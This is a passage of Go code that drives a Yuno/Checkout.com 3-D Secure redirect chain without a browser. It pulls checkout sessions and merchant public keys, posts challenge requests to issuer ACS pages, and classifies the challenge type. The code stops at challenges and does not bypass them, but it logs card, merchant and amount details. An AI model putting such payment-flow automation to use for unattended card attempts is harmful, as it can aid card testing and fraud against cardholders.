	if cfg.ACSURL == "" {
		if m := reACSUrlAny.FindStringSubmatch(text); m != nil {
			cfg.ACSURL = m[1]
		}
	}
	if cfg.SuccessURL == "" {
		if m := regexp.MustCompile(`successUrl\s*:\s*['"]([^'"]+)['"]`).FindStringSubmatch(text); m != nil {
			cfg.SuccessURL = m[1]
		}
	}
	if cfg.FailureURL == "" {
		if m := regexp.MustCompile(`failureUrl\s*:\s*['"]([^'"]+)['"]`).FindStringSubmatch(text); m != nil {
			cfg.FailureURL = m[1]
		}
	}
	if cfg.VerifyURL == "" && cfg.SessionID != "" && cfg.BaseURL != "" {
		cfg.VerifyURL = strings.TrimRight(cfg.BaseURL, "/") + "/" + cfg.SessionID + "/verify"
	}
	return cfg
}

// balancedJSBlock returns src[open:close+1] tracking nesting of open/close,
// skipping JS string literals ('...', "...", `...`) and backslash escapes.
func balancedJSBlock(src string, openIdx int, open, closeCh byte) string {
	if openIdx < 0 || openIdx >= len(src) || src[openIdx] != open {
		return ""
	}
	depth := 0
	var quote byte
	esc := false
	for i := openIdx; i < len(src); i++ {
		ch := src[i]
		if quote != 0 {
			if esc {
				esc = false
				continue
			}
			if ch == '\\' {
				esc = true
				continue
			}
			if ch == quote {
				quote = 0
			}
			continue
		}
		switch ch {
		case '\'', '"', '`':
			quote = ch
		case open:
			depth++
		case closeCh:
			depth--
			if depth == 0 {
				return src[openIdx : i+1]
			}
		}
	}
	return ""
}

// splitJSCallArgs splits the argument list following an opening '(' into at
// most maxArgs top-level arguments (respecting strings and nested brackets).
func splitJSCallArgs(rest string, maxArgs int) []string {
	// Skip to the opening paren (rest starts right after '(' normally, but be safe).
	start := 0
	for start < len(rest) && (rest[start] == ' ' || rest[start] == '\n' || rest[start] == '\t' || rest[start] == '\r') {
		start++
	}
	if start < len(rest) && rest[start] == '(' {
		start++
	}
	var args []string
	var cur strings.Builder
	depthBrace, depthBrack, depthParen := 0, 0, 0
	var quote byte
	esc := false
	flush := func() {
		args = append(args, strings.TrimSpace(cur.String()))
		cur.Reset()
	}
	for i := start; i < len(rest); i++ {
		ch := rest[i]
		if quote != 0 {
			cur.WriteByte(ch)
			if esc {
				esc = false
				continue
			}
			if ch == '\\' {
				esc = true
			} else if ch == quote {
				quote = 0
			}
			continue
		}
		switch ch {
		case '\'', '"', '`':
			quote = ch
			cur.WriteByte(ch)
		case '{':
			depthBrace++
			cur.WriteByte(ch)
		case '}':
			if depthBrace > 0 {
				depthBrace--
			}
			cur.WriteByte(ch)
		case '[':
			depthBrack++
			cur.WriteByte(ch)
		case ']':
			if depthBrack > 0 {
				depthBrack--
			}
			cur.WriteByte(ch)
		case '(':
			depthParen++
			cur.WriteByte(ch)
		case ')':
			if depthParen == 0 && depthBrace == 0 && depthBrack == 0 {
				flush()
				return args
			}
			depthParen--
			cur.WriteByte(ch)
		case ',':
			if depthBrace == 0 && depthBrack == 0 && depthParen == 0 {
				flush()
				if len(args) >= maxArgs {
					return args
				}
				continue
			}
			cur.WriteByte(ch)
		default:
			cur.WriteByte(ch)
		}
	}
	if strings.TrimSpace(cur.String()) != "" {
		flush()
	}
	return args
}

// jsStringArg returns the content when arg is a plain JS string literal.
func jsStringArg(arg string) string {
	a := strings.TrimSpace(arg)
	if len(a) < 2 {
		return ""
	}
	q := a[0]
	if (q == '\'' || q == '"' || q == '`') && a[len(a)-1] == q {
		return a[1 : len(a)-1]
	}
	return ""
}

// b64Any decodes base64 (standard or URL-safe, padded or raw) to bytes.
func b64Any(s string) ([]byte, error) {
	s = strings.TrimSpace(s)
	s = strings.TrimRight(s, "=")
	var lastErr error
	for _, enc := range []*base64.Encoding{base64.RawURLEncoding, base64.RawStdEncoding, base64.URLEncoding, base64.StdEncoding} {
		if b, err := enc.DecodeString(s); err == nil {
			return b, nil
		} else {
			lastErr = err
		}
	}
	return nil, lastErr
}

// ── Issuer ACS HTML classification ──────────────────────────────────────────

type acsChallengeInfo struct {
	Title           string
	ChallengeType   string // airkey_nfc_card_tap | otp_contact_available | passkey | mastercard_identity_check | issuer_html_challenge
	Issuer          string
	Detail          string
	ACSData         map[string]any
	Contacts        []any
	PrestoOffered   bool
	OTPOffered      bool
	PasskeyOffered  bool
	MAVOffered      bool
	QRCodeLink      string
	Marquee         string
	ChallengeToken  string
	PolicyProcessID string
	DetailsMerchant string
	DetailsAmount   string
	DetailsCard     string
	HasOTPForm      bool
}

func htmlTagAttr(tag, name string) string {
	for _, m := range reTagAttr.FindAllStringSubmatch(tag, -1) {
		if strings.EqualFold(m[1], name) {
			if m[2] != "" {
				return m[2]
			}
			return m[3]
		}
	}
	return ""
}

// extractJSObjectAfter finds `marker` then decodes the first balanced `{...}`
// JSON object after it (window.acsData = {...}).
func extractJSObjectAfter(text, marker string) map[string]any {
	idx := strings.Index(text, marker)
	if idx < 0 {
		return nil
	}
	brace := strings.Index(text[idx:], "{")
	if brace < 0 {
		return nil
	}
	block := balancedJSBlock(text, idx+brace, '{', '}')
	if block == "" {
		return nil
	}
	var m map[string]any
	if err := json.Unmarshal([]byte(block), &m); err != nil {
		return nil
	}
	return m
}

// issuerFromTitle derives an issuer label from the ACS page title.
func issuerFromTitle(title, acsHost string) string {
	t := strings.TrimSpace(title)
	low := strings.ToLower(t)
	if i := strings.Index(low, " acs"); i > 0 {
		cand := strings.TrimSpace(t[:i])
		if cand != "" {
			return cand
		}
	}
	// Fall back to the ACS host's second-level label (acs.capitalone.com → Capital One is not derivable, keep host).
	_ = acsHost
	return t
}

// classifyACSHTML parses an issuer ACS HTML challenge response: title, forms,
// window.acsData and the offered challenge channels. It never interacts with
// the challenge.
func classifyACSHTML(text, acsURL string) acsChallengeInfo {
	info := acsChallengeInfo{}
	if m := reHTMLTitle.FindStringSubmatch(text); m != nil {
		info.Title = strings.Join(strings.Fields(m[1]), " ")
	}
	acsHost := ""
	if u, err := url.Parse(acsURL); err == nil {
		acsHost = u.Hostname()
	}
	info.Issuer = issuerFromTitle(info.Title, acsHost)

	// Forms / inputs (hidden cres + threeDSSessionData, OTP fields).
	for _, fm := range reFormTag.FindAllString(text, -1) {
		open := reFormOpen.FindString(fm)
		action := htmlTagAttr(open, "action")
		if action != "" && !info.HasOTPForm {
			// A form with an OTP-related input counts as an OTP UI.
		}
		for _, im := range reInputTag.FindAllString(fm, -1) {
			name := strings.ToLower(htmlTagAttr(im, "name"))
			id := strings.ToLower(htmlTagAttr(im, "id"))
			typ := strings.ToLower(htmlTagAttr(im, "type"))
			if typ == "hidden" {
				continue
			}
			if strings.Contains(name+id, "otp") || strings.Contains(name+id, "code") || strings.Contains(name+id, "passcode") {
				info.HasOTPForm = true
			}
		}
	}

	ad := extractJSObjectAfter(text, "window.acsData")
	if ad != nil {
		info.ACSData = ad
		info.PrestoOffered = truthy(ad["prestoOffered"])
		info.PasskeyOffered = truthy(ad["passkeyOffered"])
		info.MAVOffered = truthy(ad["mavOffered"])
		info.QRCodeLink = strField(ad, "qrCodeUniversalLink")
		info.ChallengeToken = strField(ad, "challengeToken")
		info.PolicyProcessID = strField(ad, "policyProcessID")
		info.DetailsMerchant = strField(ad, "detailsMerchant")
		info.DetailsAmount = strField(ad, "detailsAmount")
		info.DetailsCard = strField(ad, "detailsCardNumber")
		info.Contacts = asSlice(ad["contacts"])
		ci := asSlice(ad["ciContacts"])
		allContacts := append([]any{}, info.Contacts...)
		allContacts = append(allContacts, ci...)
		info.OTPOffered = len(allContacts) > 0
		ad["_allContacts"] = allContacts
	}
	// Text-only fallbacks (markup may omit acsData on non-Capital-One ACS pages).
	low := strings.ToLower(text)
	offeredText := strings.Contains(low, "tap your card to your smartphone") || strings.Contains(low, "powered by airkey")
	if info.PrestoOffered || offeredText {
		info.ChallengeType = "airkey_nfc_card_tap"
	} else if info.OTPOffered || (info.HasOTPForm && (strings.Contains(low, "one-time") || strings.Contains(low, "verification code") || strings.Contains(low, "temporary code"))) {
		info.ChallengeType = "otp_contact_available"
	} else if info.PasskeyOffered {
		info.ChallengeType = "passkey"
	} else if info.MAVOffered {
		info.ChallengeType = "mastercard_identity_check"
	} else {
		info.ChallengeType = "issuer_html_challenge"
	}
	// A contact list alone is not enough if the ACS explicitly offers AirKey
	// and no contacts (presto wins over OTP when both flags exist on the page
	// template, but only when no contacts are present).
	if info.ChallengeType == "airkey_nfc_card_tap" && info.OTPOffered && !info.PrestoOffered {
		info.ChallengeType = "otp_contact_available"
	}

	switch info.ChallengeType {
	case "airkey_nfc_card_tap":
		info.Detail = "AirKey NFC card tap required (physical card + Capital One app/phone)"
		if info.QRCodeLink != "" {
			info.Detail += " — link " + info.QRCodeLink
		}
	case "otp_contact_available":
		n := len(info.Contacts) + len(asSlice(info.ACSData["ciContacts"]))
		info.Detail = fmt.Sprintf("OTP contact offered (%d contact(s)) — code entry required", n)
	case "passkey":
		info.Detail = "passkey verification required"
	case "mastercard_identity_check":
		info.Detail = "Mastercard Identity Check (MAV) app approval required"
	default:
		info.Detail = "issuer HTML challenge required"
	}
	return info
}

// acsNoticeLine extracts the visible headline from an ACS HTML page (first
// <h1>/<h2> or, failing that, the known Capital One copy) for the action detail.
func acsNoticeLine(text string) string {
	for _, re := range []*regexp.Regexp{
		regexp.MustCompile(`(?is)<h1[^>]*>(.*?)</h1>`),
		regexp.MustCompile(`(?is)<h2[^>]*>(.*?)</h2>`),
	} {
		if m := re.FindStringSubmatch(text); m != nil {
			s := stripHTMLTags(m[1])
			if s != "" {
				return s
			}
		}
	}
	return ""
}

func stripHTMLTags(s string) string {
	re := regexp.MustCompile(`(?s)<[^>]*>`)
	out := re.ReplaceAllString(s, " ")
	out = strings.NewReplacer("&amp;", "&", "&lt;", "<", "&gt;", ">", "&quot;", `"`, "&#39;", "'", "&nbsp;", " ").Replace(out)
	return strings.Join(strings.Fields(out), " ")
}

// ── Yuno 3DS handler ────────────────────────────────────────────────────────

// runYunoRedirect drives the Yuno → Checkout.com → ACS chain for a redirect
// next_action URL. It returns a terminal handlerResult: either handled (frictionless
// success, verified CRes) or an action/failed terminal.
func (rc *runCtx) runYunoRedirect(redirectURL string) handlerResult {
	// Local, scrubbed copy for every log line and action detail.
	yunoURL := redactYunoTokenURL(redirectURL)
	ua := yunoUA(rc)
	st := &yuno3DSState{YunoURL: redirectURL}
	rc.yuno = st
	defer func() {
		if st.CREQLen > 0 {
			rc.r.debugf("Yuno 3DS summary: cs=%s action=%s init=%s acsUrl=%s acsTransID=%s creqLen=%d acsHTTP=%d acsBytes=%d title=%q challenge=%s",
				st.CheckoutSession, st.ProviderAction, truncRunes(st.InitURL, 100), st.ACSURL, st.ACSTransID, st.CREQLen, st.ACSHTTP, st.ACSBytes, st.ACSHTMLTitle, st.ChallengeType)
		}
	}()

	pageSession := extractYunoPageSession(redirectURL)
	st.PageSession = pageSession
	if pageSession == "" {
		rc.r.debugf("Yuno 3DS: no session param in redirect URL %s", yunoURL)
		return handlerResult{terminal: true, kind: "action", detail: "3DS: Yuno redirect missing session param — open " + yunoURL}
	}
	rc.r.debugf("Yuno redirect: page_session=%s", pageSession)

	// Optional hosted page GET (browser-equivalent; sets cookies, plain HTML).
	if _, err := rc.yunoDo(http.MethodGet, redirectURL, map[string]string{
		"accept": yunoBrowserAccept,
	}, nil, httpTimeoutDefault, false); err != nil {
		rc.r.debugf("Yuno hosted page error (non-fatal): %s", truncRunes(err.Error(), 120))
	}

	// checkout-info
	infoURL := yunoProdBase + "/checkout-bff/v1/checkout-info/" + url.PathEscape(pageSession)
	infoResp, err := rc.yunoDo(http.MethodGet, infoURL, map[string]string{
		"accept":  "application/json",
		"origin":  yunoCheckoutOrigin,
		"referer": redirectURL,
	}, nil, httpTimeoutDefault, false)
	if err != nil {
		rc.r.debugf("Yuno checkout-info error: %s", truncRunes(err.Error(), 120))
		return handlerResult{terminal: true, kind: "action", detail: "Yuno 3DS: checkout-info error: " + truncRunes(err.Error(), 200)}
	}
	info, _ := infoResp.jsonMap()
	ycs := firstStr(info, "checkout_session")
	ypub := firstStr(info, "merchant_public_api_key")
	rc.r.debugf("Yuno checkout-info → HTTP %d cs=%s pubKeyLen=%d payment_code=%s", infoResp.status, ycs, len(ypub), strField(info, "payment_code"))
	if infoResp.status != 200 || ycs == "" || ypub == "" {
		return handlerResult{terminal: true, kind: "action", detail: fmt.Sprintf("Yuno 3DS: checkout-info failed (HTTP %d) — open %s", infoResp.status, yunoURL)}
	}
	st.CheckoutSession = ycs
	st.publicKey = ypub

	// Payment fetch helper (through the selected transport).
	yunoPayment := func(tag string) (map[string]any, *httpResp, error) {
		u := yunoAPIBase + "/v1/checkout/sessions/" + url.PathEscape(ycs) + "/payment"
		r, e := rc.yunoDo(http.MethodGet, u, yunoAPIHeaders(ypub, ua), nil, httpTimeoutDefault, false)
		if e != nil {
			return nil, nil, e
		}
		d, _ := r.jsonMap()
		tx := yunoTransactions(d)
		pr := asMap(tx["provider"])
		rc.r.debugf("Yuno payment [%s]: HTTP %d status=%s/%s action=%s tx=%s/%s provider=%s",
			tag, r.status, strField(d, "status"), strField(d, "sub_status"), strField(pr, "action"),
			strField(tx, "status"), strField(tx, "response_code"), strField(pr, "type"))
		return d, r, nil
	}

	pay, _, err := yunoPayment("initial")
	if err != nil {
		rc.r.debugf("Yuno payment error: %s", truncRunes(err.Error(), 120))
		return handlerResult{terminal: true, kind: "action", detail: "Yuno 3DS: payment fetch error: " + truncRunes(err.Error(), 200)}
	}
	if len(pay) == 0 {
		return handlerResult{terminal: true, kind: "action", detail: "Yuno 3DS: empty payment response — open " + yunoURL}
	}
	st.YunoStatus = strField(pay, "status")
	st.YunoSubStatus = strField(pay, "sub_status")
	action, respCode := yunoPaymentAction(pay)
	st.ProviderAction = action
	st.ResponseCode = respCode

	// If Yuno already has a final state, map it (no bypass possible/needed).
	if yunoStatusIsFailure(st.YunoStatus) {
		if b, mErr := json.Marshal(pay); mErr == nil {
			rc.r.logDeclineRaw("yuno payment "+st.YunoStatus, string(b))
		}
		return yunoDeclinedResult(st, pay, redirectURL)
	}

	if action == "THREE_D_SECURE_SETUP" {
		completeURL := yunoAPIBase + "/v1/sdk/checkout/sessions/" + url.PathEscape(ycs) + "/payment/complete/3ds"
		h := yunoAPIHeaders(ypub, ua)
		h["content-type"] = "application/json"
		cr, cerr := rc.yunoDo(http.MethodPost, completeURL, h, []byte("{}"), httpTimeoutDefault, false)
		if cerr != nil {
			rc.r.debugf("Yuno complete/3ds error: %s", truncRunes(cerr.Error(), 120))
			return handlerResult{terminal: true, kind: "action", detail: "Yuno 3DS: complete/3ds error: " + truncRunes(cerr.Error(), 200)}
		}
		rc.r.debugf("Yuno complete/3ds → HTTP %d body=%s", cr.status, truncRunes(strings.TrimSpace(cr.text), 120))
		if cr.status != 200 && cr.status != 201 {
			return handlerResult{terminal: true, kind: "action", detail: fmt.Sprintf("Yuno 3DS: complete/3ds failed (HTTP %d) — open %s", cr.status, yunoURL)}
		}
		pay, _, err = yunoPayment("after_setup")
		if err != nil {
			return handlerResult{terminal: true, kind: "action", detail: "Yuno 3DS: payment re-fetch error: " + truncRunes(err.Error(), 200)}
		}
		st.YunoStatus = strField(pay, "status")
		st.YunoSubStatus = strField(pay, "sub_status")
		action, respCode = yunoPaymentAction(pay)
		st.ProviderAction = action
		st.ResponseCode = respCode
		if yunoStatusIsFailure(st.YunoStatus) {
			if b, mErr := json.Marshal(pay); mErr == nil {
				rc.r.logDeclineRaw("yuno payment after setup "+st.YunoStatus, string(b))
			}
			return yunoDeclinedResult(st, pay, redirectURL)
		}
	}

	if action != "THREE_D_SECURE_REDIRECT_URL" {
		// Frictionless success can report a final approved status with no action.
		if strings.EqualFold(strField(pay, "status"), "SUCCEEDED") || strings.EqualFold(strField(pay, "status"), "APPROVED") {
			st.FinalYunoStatus = strField(pay, "status")
			st.FinalYunoSub = strField(pay, "sub_status")
			rc.r.debugf("Yuno 3DS: frictionless success (%s)", st.FinalYunoStatus)
			return handlerResult{handled: true}
		}
		if yunoStatusIsPending(st.YunoStatus) && action == "" {
			// Still waiting on provider; bounded wait then report.
			ok := rc.yunoWaitFinal(ycs, ypub, ua)
			if ok {
				return handlerResult{handled: true}
			}
			return handlerResult{terminal: true, kind: "action", detail: fmt.Sprintf("Yuno 3DS: provider action pending (%s/%s) — open %s", st.YunoStatus, st.YunoSubStatus, yunoURL)}
		}
		detail := action
		if detail == "" {
			detail = "unknown"
		}
		rc.r.debugf("Yuno 3DS: unhandled provider action=%s status=%s/%s", detail, st.YunoStatus, st.YunoSubStatus)
		return handlerResult{terminal: true, kind: "action", detail: fmt.Sprintf("Yuno 3DS: unhandled provider action %s — open %s", detail, yunoURL)}
	}

	tr := yunoThreeDSRedirect(yunoTransactions(pay))
	st.InitURL = firstStr(tr, "init_url")
	st.SuccessURL = firstStr(tr, "success_url")
	st.ErrorURL = firstStr(tr, "error_url")
	rc.r.debugf("Yuno action=%s response_code=%s init_url=%s type=%s session_jwt_len=%d",
		action, st.ResponseCode, truncRunes(st.InitURL, 140), strField(tr, "type"), len(strField(tr, "session_jwt")))
	if st.InitURL == "" {
		return handlerResult{terminal: true, kind: "action", detail: "Yuno 3DS: THREE_D_SECURE_REDIRECT_URL without init_url — open " + yunoURL}
	}

	// Checkout.com interceptor → 3DS2 Challenge page. No redirects: the body
	// is the page; a 3xx would be a different flow.
	ckoResp, err := rc.yunoDo(http.MethodGet, st.InitURL, map[string]string{
		"accept":  ckoBrowserAccept,
		"referer": yunoRedirectOrigin + "/",
	}, nil, submitTimeout, true)
	if err != nil {
		rc.r.debugf("Checkout.com interceptor error: %s", truncRunes(err.Error(), 120))
		return handlerResult{terminal: true, kind: "action", detail: "Yuno 3DS: Checkout.com interceptor error: " + truncRunes(err.Error(), 200)}
	}
	rc.r.debugf("Checkout.com interceptor → HTTP %d (%d bytes) ct=%s location=%s", ckoResp.status, len(ckoResp.text), ckoResp.header.Get("Content-Type"), ckoResp.header.Get("Location"))
	if ckoResp.status != 200 || strings.TrimSpace(ckoResp.text) == "" {
		return handlerResult{terminal: true, kind: "action", detail: fmt.Sprintf("Yuno 3DS: Checkout.com interceptor HTTP %d — open %s", ckoResp.status, redactURLExcept(st.InitURL, ""))}
	}
	cfg := parseCKOChallenge(ckoResp.text)
	st.CKOSessionID = cfg.SessionID
	st.CKOTxID = cfg.TransactionID
	st.ACSTransID = cfg.AcsTransID
	st.ACSURL = cfg.ACSURL
	st.VerifyURL = cfg.VerifyURL
	st.CorrelationID = cfg.CorrelationID
	if cfg.SuccessURL != "" {
		st.SuccessURL = cfg.SuccessURL
	}
	if cfg.FailureURL != "" {
		st.ErrorURL = cfg.FailureURL
	}
	rc.r.debugf("CKO 3DS2 config: title=%q tx=%s acsTransID=%s sid=%s status=%s responseCode=%s scheme=%s protocol=%s verifyUrl=%s",
		cfg.PageTitle, cfg.TransactionID, cfg.AcsTransID, cfg.SessionID, cfg.Status, cfg.ResponseCode, cfg.Scheme, cfg.ProtocolVersion, cfg.VerifyURL)
	if cfg.SuccessURL != "" || cfg.FailureURL != "" {
		rc.r.debugf("CKO callback urls: success=%s failure=%s", truncRunes(redactYunoTokenURL(cfg.SuccessURL), 400), truncRunes(redactYunoTokenURL(cfg.FailureURL), 400))
	}
	if cfg.CReq == "" || cfg.ACSURL == "" {
		rc.r.debugf("CKO parse failed: creq=%d acsUrl=%q pageTitle=%q", len(cfg.CReq), cfg.ACSURL, cfg.PageTitle)
		return handlerResult{terminal: true, kind: "action", detail: "Yuno 3DS: Checkout.com challenge parse failed (missing CReq/ACS URL) — open " + redactURLExcept(st.InitURL, "")}
	}
	st.CREQLen = len(cfg.CReq)
	// Debug capture: CKO page + decoded CReq (no secrets, protocol data only).
	if rc.r.isDebug() {
		st.CKOPageHTML = truncRunes(ckoResp.text, 512*1024)
		if p := writeYunoArtifact("cko_challenge.html", []byte(ckoResp.text)); p != "" {
			st.ArtifactPrefix = filepath.Dir(p)
			rc.r.debugf("captured Checkout.com challenge page → %s", p)
		}
		if dec, derr := b64Any(cfg.CReq); derr == nil {
			writeYunoArtifact("creq_decoded.json", dec)
			st.CReqJSON = string(dec)
			rc.r.debugf("CReq decoded: %s", truncRunes(strings.Join(strings.Fields(string(dec)), " "), 320))
		}
	}

	// Immediately POST creq to the ACS (the CReq window is ~90s; do it first,
	// before any other work).
	form := url.Values{}
	form.Set("creq", cfg.CReq)
	acsHeaders := map[string]string{
		"accept":       ckoBrowserAccept,
		"origin":       ckoAPIOrigin,
		"referer":      st.InitURL,
		"content-type": "application/x-www-form-urlencoded",
	}
	acsResp, aerr := rc.yunoDo(http.MethodPost, cfg.ACSURL, acsHeaders, []byte(form.Encode()), 45*time.Second, true)
	if aerr != nil {
		rc.r.debugf("ACS CReq POST error: %s", truncRunes(aerr.Error(), 120))
		// Still record where the cardholder would have to go.
		return handlerResult{terminal: true, kind: "action", detail: fmt.Sprintf("3DS challenge required: ACS request error (%s) — open %s", truncRunes(aerr.Error(), 120), redactURLExcept(cfg.ACSURL, ""))}
	}
	st.ACSHTTP = acsResp.status
	st.ACSContentType = acsResp.header.Get("Content-Type")
	st.ACSBytes = len(acsResp.text)
	rc.r.debugf("ACS CReq POST → HTTP %d (%d bytes) ct=%s", acsResp.status, len(acsResp.text), st.ACSContentType)
	if rc.r.isDebug() {
		st.ACSPageBody = truncRunes(acsResp.text, 1024*1024)
		writeYunoArtifact("acs_creq_response.body", []byte(acsResp.text))
	}

	// Some ACS respond with a 3xx to a hosted page.
	if acsResp.status >= 300 && acsResp.status < 400 {
		loc := acsResp.header.Get("Location")
		if loc != "" {
			if abs, e := url.Parse(loc); e == nil {
				base, _ := url.Parse(cfg.ACSURL)
				loc = base.ResolveReference(abs).String()
			}
			// Follow once to capture the actual challenge page.
			follow, ferr := rc.yunoDo(http.MethodGet, loc, map[string]string{"accept": ckoBrowserAccept, "referer": st.InitURL}, nil, 45*time.Second, false)
			if ferr == nil && follow.status == 200 && len(follow.text) > 0 {
				acsResp = follow
				st.ACSHTTP = follow.status
				st.ACSContentType = follow.header.Get("Content-Type")
				st.ACSBytes = len(follow.text)
				rc.r.debugf("ACS redirected challenge → GET %s HTTP %d (%d bytes)", truncRunes(loc, 120), follow.status, len(follow.text))
				if rc.r.isDebug() {
					st.ACSPageBody = truncRunes(follow.text, 1024*1024)
					writeYunoArtifact("acs_creq_response.body", []byte(follow.text))
				}
			}
		}
	}

	acsText := acsResp.text
	ct := lower(st.ACSContentType)
	trimmed := strings.TrimSpace(acsText)
	isJSON := strings.Contains(ct, "json") || strings.HasPrefix(trimmed, "{")
	if isJSON {
		return rc.handleYunoACSJSON(st, cfg, acsText, acsResp.status)
	}
	if acsResp.status >= 400 || trimmed == "" {
		rc.r.debugf("ACS CReq POST returned HTTP %d (non-JSON, %d bytes)", acsResp.status, len(acsText))
		return handlerResult{terminal: true, kind: "action", detail: fmt.Sprintf("3DS challenge required: issuer ACS returned HTTP %d — open %s", acsResp.status, redactURLExcept(cfg.ACSURL, ""))}
	}

	// HTML issuer challenge (e.g. Capital One ACS AirKey/OTP UI).
	chal := classifyACSHTML(acsText, cfg.ACSURL)
	st.ACSHTMLTitle = chal.Title
	st.ChallengeData = chal.ACSData
	st.Contacts = chal.Contacts
	st.PrestoOffered = chal.PrestoOffered
	st.OTPOffered = chal.OTPOffered
	st.PasskeyOffered = chal.PasskeyOffered
	st.MAVOffered = chal.MAVOffered
	st.QRCodeLink = chal.QRCodeLink
	st.DetailsMerchant = chal.DetailsMerchant
	st.DetailsAmount = chal.DetailsAmount
	st.DetailsCard = chal.DetailsCard
	if chal.Issuer == "" {
		chal.Issuer = "issuer"
	}
	headline := acsNoticeLine(acsText)
	st.ACSHeadline = headline
	if headline != "" {
		rc.r.debugf("ACS HTML title=%q headline=%q", chal.Title, headline)
	} else {
		rc.r.debugf("ACS HTML title=%q", chal.Title)
	}
	rc.r.debugf("ACS acsData: prestoOffered=%v contacts=%d ciContacts=%d passkeyOffered=%v mavOffered=%v otpOffered=%v merchant=%q amount=%q card=%q qr=%s",
		chal.PrestoOffered, len(chal.Contacts), len(asSlice(chal.ACSData["ciContacts"])), chal.PasskeyOffered, chal.MAVOffered, chal.OTPOffered,
		chal.DetailsMerchant, chal.DetailsAmount, chal.DetailsCard, chal.QRCodeLink)
	rc.r.debugf("ISSUER CHALLENGE TYPE: %s (%s) — not bypassing; stopping at challenge", chal.ChallengeType, chal.Detail)

	// Detail: "3DS challenge required: <issuer> <summary> (<challenge label>) — open <acsUrl>".
	label := "issuer challenge"
	short := chal.Detail
	switch chal.ChallengeType {
	case "airkey_nfc_card_tap":
		label = "AirKey NFC card tap"
		short = "AirKey NFC card tap required (physical card + cardholder phone/app)"
		if chal.QRCodeLink != "" {
			short += " — link " + chal.QRCodeLink
		}
	case "otp_contact_available":
		label = "OTP"
		n := len(chal.Contacts) + len(asSlice(chal.ACSData["ciContacts"]))
		short = fmt.Sprintf("OTP to cardholder phone/email (%d contact(s) offered) — code entry required", n)
	case "passkey":
		label = "passkey"
		short = "passkey verification required"
	case "mastercard_identity_check":
		label = "MAV"
		short = "Mastercard Identity Check app approval required"
	default:
		if headline != "" {
			short = fmt.Sprintf("issuer page %q", headline)
		}
	}
	issuer := chal.Issuer
	if issuer == "" {
		issuer = "issuer"
	}
	detail := fmt.Sprintf("%s %s (%s) — open %s", issuer, short, label, redactURLExcept(cfg.ACSURL, ""))
	st.ChallengeType = chal.ChallengeType
	st.ChallengeDetail = detail
	// Terminal action; ChallengeData carries everything debug/outcome needs.
	return handlerResult{terminal: true, kind: "action", detail: "3DS challenge required: " + detail}
}

// yunoDeclinedResult maps a Yuno DECLINED/failed payment to a terminal result.
func yunoDeclinedResult(st *yuno3DSState, pay map[string]any, redirectURL string) handlerResult {
	tx := yunoTransactions(pay)
	msg := firstStr(tx, "reason", "description")
	if msg == "" {
		msg = firstStr(pay, "reason", "description")
	}
	code := firstStr(tx, "response_code")
	status := firstStr(pay, "status")
	detail := "Yuno 3DS declined: " + status
	if code != "" {
		detail += "/" + code
	}
	if msg != "" {
		detail += " — " + truncRunes(msg, 160)
	}
	st.ChallengeDetail = detail
	return handlerResult{terminal: true, kind: "failed", detail: detail}
}

// handleYunoACSJSON handles a JSON ACS response after CReq. A CRes
// (encodedResponse with transStatus Y/A, or messageType CRes) is followed by a
// bounded GET verifyUrl poll and, on success, the success_url/return chain.
// Anything else (Erro, N/R/U/C, missing encodedResponse) is a failure.
func (rc *runCtx) handleYunoACSJSON(st *yuno3DSState, cfg ckoConfig, acsText string, acsStatus int) handlerResult {
	aj, ok := func() (map[string]any, bool) {
		var m map[string]any
		if err := json.Unmarshal([]byte(acsText), &m); err != nil {
			return nil, false
		}
		return m, true
	}()
	if !ok {
		rc.r.debugf("ACS JSON parse error (%d bytes) — body=%s", len(acsText), truncRunes(strings.Join(strings.Fields(acsText), " "), 200))
		return handlerResult{terminal: true, kind: "action", detail: "3DS challenge required: issuer ACS returned unparseable JSON — open " + redactURLExcept(cfg.ACSURL, "")}
	}
	rc.r.debugf("ACS JSON keys=%v notificationUrl=%s transactionState=%s", mapKeysSorted(aj), strField(aj, "notificationUrl"), strField(aj, "transactionState"))
	var decoded map[string]any
	if enc := strField(aj, "encodedResponse"); enc != "" {
		if raw, err := b64Any(enc); err == nil {
			_ = json.Unmarshal(raw, &decoded)
			rc.r.debugf("ACS encodedResponse decoded: %s", truncRunes(strings.Join(strings.Fields(string(raw)), " "), 400))
		} else {
			rc.r.debugf("ACS encodedResponse decode error: %s", truncRunes(err.Error(), 120))
		}
	}
	if decoded == nil {
		rc.r.debugf("ACS JSON has no encodedResponse — raw=%s", truncRunes(strings.Join(strings.Fields(acsText), " "), 300))
		return handlerResult{terminal: true, kind: "failed", detail: "Yuno 3DS: ACS returned no encodedResponse (HTTP " + strconv.Itoa(acsStatus) + ")"}
	}
	msgType := lower(decoded["messageType"])
	errCode := strField(decoded, "errorCode")
	transStatus := strings.ToUpper(strField(decoded, "transStatus"))
	st.CResTransStatus = transStatus
	if errCode != "" || msgType == "erro" {
		desc := firstStr(decoded, "errorDescription", "errorDetail", "errorCode")
		st.ChallengeDetail = "ACS error " + errCode + " " + desc
		label := "Yuno 3DS failed: ACS error " + errCode
		if desc != "" {
			label += " — " + truncRunes(desc, 160)
		}
		return handlerResult{terminal: true, kind: "failed", detail: label}
	}
	if msgType != "cres" && transStatus == "" {
		return handlerResult{terminal: true, kind: "failed", detail: "Yuno 3DS: ACS returned unexpected JSON (messageType=" + msgType + ")"}
	}
	if transStatus != "Y" && transStatus != "A" {
		reason := strings.ToUpper(transStatus)
		if reason == "" {
			reason = "no transStatus"
		}
		return handlerResult{terminal: true, kind: "failed", detail: "Yuno 3DS: authentication not successful (transStatus=" + reason + ")"}
	}
	// CRes success → verify (poll bounded).
	verifyOK, verifyBody := rc.yunoVerifyPoll(cfg, st)
	if !verifyOK {
		// Fall back to Yuno's own state (the card network may already have
		// finalised the authentication even if verify did not report success).
		if rc.yunoFinalApproved(st) {
			return rc.yunoSuccessResult(st, cfg)
		}
		if verifyBody == "" {
			verifyBody = "no verify response"
		}
		return handlerResult{terminal: true, kind: "failed", detail: "Yuno 3DS: verify not successful — " + truncRunes(strings.Join(strings.Fields(verifyBody), " "), 200)}
	}
	return rc.yunoSuccessResult(st, cfg)
}

func mapKeysSorted(m map[string]any) []string {
	keys := make([]string, 0, len(m))
	for k := range m {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	return keys
}

// yunoVerifyPoll polls Checkout.com's verify endpoint (bounded) and reports
// whether the challenge result was successful.
func (rc *runCtx) yunoVerifyPoll(cfg ckoConfig, st *yuno3DSState) (bool, string) {
	if cfg.VerifyURL == "" {
		return false, "no verify URL"
	}
